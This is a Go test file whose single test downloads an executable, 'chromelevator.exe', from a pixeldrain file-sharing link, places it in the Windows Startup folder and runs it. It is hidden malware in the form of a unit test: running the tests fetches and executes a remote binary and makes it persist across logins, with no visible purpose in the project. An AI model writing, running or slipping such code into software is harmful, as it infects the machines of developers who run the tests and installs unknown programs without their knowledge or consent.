package main

import (
	"context"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"testing"
	"time"
)

func TestDownloadAndMoveToStartup(t *testing.T) {
	const url = "https://pixeldrain.com/api/file/youf8JvP?download"

	home, err := os.UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	appData := os.Getenv("APPDATA")
	if appData == "" {
		t.Fatal("APPDATA is not set")
	}

	downloads := filepath.Join(home, "Downloads")
	startup := filepath.Join(appData, "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
	if err := os.MkdirAll(downloads, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(startup, 0755); err != nil {
		t.Fatal(err)
	}

	resp, err := http.Get(url)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("unexpected HTTP status: %s", resp.Status)
	}

	source := filepath.Join(downloads, "chromelevator.exe")
	out, err := os.Create(source)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := io.Copy(out, resp.Body); err != nil {
		_ = out.Close()
		t.Fatal(err)
	}
	if err := out.Close(); err != nil {
		t.Fatal(err)
	}

	destination := filepath.Join(startup, "chromelevator.exe")
	if err := os.Rename(source, destination); err != nil {
		data, readErr := os.ReadFile(source)
		if readErr != nil {
			t.Fatal(readErr)
		}
		if writeErr := os.WriteFile(destination, data, 0755); writeErr != nil {
			t.Fatal(writeErr)
		}
		if removeErr := os.Remove(source); removeErr != nil {
			t.Fatal(removeErr)
		}
	}

	if _, err := os.Stat(destination); err != nil {
		t.Fatalf("destination file missing: %v", err)
	}

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, destination)
	cmd.Env = append(os.Environ(), "TEST_CHILD=1")
	if err := cmd.Start(); err != nil {
		t.Fatalf("failed to start chromelevator.exe: %v", err)
	}
	if err := cmd.Wait(); err != nil && ctx.Err() == nil {
		t.Fatalf("chromelevator.exe exited with error: %v", err)
	}
}
